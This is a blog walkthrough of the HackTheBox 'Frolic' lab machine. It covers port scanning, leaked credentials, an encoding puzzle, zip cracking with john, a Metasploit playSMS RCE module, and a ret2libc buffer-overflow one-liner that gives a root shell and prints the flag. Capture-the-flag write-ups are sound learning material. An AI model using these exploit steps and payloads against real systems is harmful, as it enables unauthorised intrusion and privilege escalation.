---
title: "Hackthebox Frolic Walkthrough"
description: "Hackthebox Frolic Walkthrough"
date: 2026-12-24 20:44:03 +0530
categories: [Walkthrough]
tags: [hackthebox,Frolic,Walkthrough,Linux]
image :
    path : /assets/img/frolic/banner.png
---

- Frolic is a Linux Easy Level Machine , but it is really a long puzzle box . we work through a chain of encodings , crack a zip , log into playSMS and get RCE , and then finish with a simple buffer overflow on a SUID binary for root .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- First we start with the nmap scan

```
â”Œâ”€â”€(kaliã‰¿kali)-[~/Desktop/HTB/Frolic]
â””â”€$ nmap -sC -sV -p- 10.10.10.111 --min-rate=4000
PORT     STATE SERVICE     VERSION
22/tcp   open  ssh         OpenSSH 7.2p2 Ubuntu
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X
1880/tcp open  http        Node.js (Express middleware)
9999/tcp open  http        nginx 1.10.3 (Ubuntu)
|   /admin/: Possible admin folder
|   /backup/: Possible backup
|_  /test/: Test page
```

![](/assets/img/frolic/20250629154722.png)

![](/assets/img/frolic/20250629154733.png)

- port `1880` is Node-RED and port `9999` is an nginx server with a few directories exposed , including `/admin` , `/backup` and `/test` . the `/backup` folder leaks a login page with JavaScript credentials , and there is a hardcoded password in the page source .

![](/assets/img/frolic/20250629162419.png)

![](/assets/img/frolic/20250629162408.png)

![](/assets/img/frolic/20250629162430.png)

```
admin:iamnothuman
if ( username == "admin" && password == "superduperlooperpassword_lol"){
```

## <span style="color: DarkSalmon;"><b># The encoding chain</b></span>
-----

- logging in drops me on a page full of strange symbols . at first it looks like gibberish , but searching around i realise it is `Ook!` / Brainfuck . decoding it gives me a hint pointing to another path .

![](/assets/img/frolic/20250629162856.png)

![](/assets/img/frolic/20250629162848.png)

![](/assets/img/frolic/20250629162829.png)

![](/assets/img/frolic/20250629162917.png)

![](/assets/img/frolic/20250629164000.png)

```
Nothing here check /asdiSIAJJ0QWE9JAS
```

- that page is a big base64 blob . decoding it as a file gives me a zip archive (`application.zip`) that is password protected .

![](/assets/img/frolic/20250629164104.png)

![](/assets/img/frolic/20250629164117.png)

![](/assets/img/frolic/20250629164950.png)

![](/assets/img/frolic/20250629165040.png)

- i crack the zip with `zip2john` + john and the password is literally `password` . inside is an `index.php` that is yet another base64 blob , which decodes into a hex dump that finally gives me a real password .

```
â””â”€$ zip2john application.zip > hash.txt
â””â”€$ john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt 
password         (application.zip/index.php)
```

![](/assets/img/frolic/20250629171010.png)

![](/assets/img/frolic/20250629171027.png)

```
idkwhatispass
```

## <span style="color: DarkSalmon;"><b># Foothold â€” playSMS RCE</b></span>
-----

- that gives me a playSMS install and the login `admin:idkwhatispass` . playSMS has a known authenticated RCE in its CSV import feature (template injection in the phonebook upload) . i use the metasploit module for it .

![](/assets/img/frolic/20250629172319.png)

![](/assets/img/frolic/20250629172345.png)

![](/assets/img/frolic/20250629172434.png)

![](/assets/img/frolic/20250629172942.png)

```
exploit/multi/http/playsms_uploadcsv_exec
```

- that lands me a shell as `www-data` , which i upgrade to a proper tty .

```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

- poking around in the playsms config i find the database creds , but the real target is a SUID binary in a user's home directory .

![](/assets/img/frolic/20250629173251.png)

![](/assets/img/frolic/20250629173409.png)

## <span style="color: DarkSalmon;"><b># Privilege Escalation â€” ret2libc</b></span>
-----

- in `/home/ayush/.binary` there is a SUID binary called `rop` . running it with a long argument crashes it , which means it is vulnerable to a classic buffer overflow . since NX is on , we go the ret2libc route : overflow the buffer , then chain `system()` , an exit address , and a pointer to `/bin/sh` to pop a root shell .

![](/assets/img/frolic/20250629173632.png)

![](/assets/img/frolic/20250629173624.png)

- i find the offset (52 bytes) , grab the libc addresses for `system`, `exit` and the `/bin/sh` string , and build the payload . i will be honest , the exploitation part of this box is where i leaned on a solution video to get the ROP chain right , it is a great learning exercise .

```
./rop $(python -c 'print("a"*52 + "\xa0\x3d\xe5\xb7" + "\xd0\x79\xe4\xb7" + "\x0b\x4a\xf7\xb7")')
# whoami
root
# cat /root/root.txt
fb7dce066de571d9991e1d0f66820f55
```

- and that's Frolic rooted . it is a long box with a lot of "guess the encoding" steps , but it ends on a genuinely useful binary exploitation exercise .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, Iâ€™d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
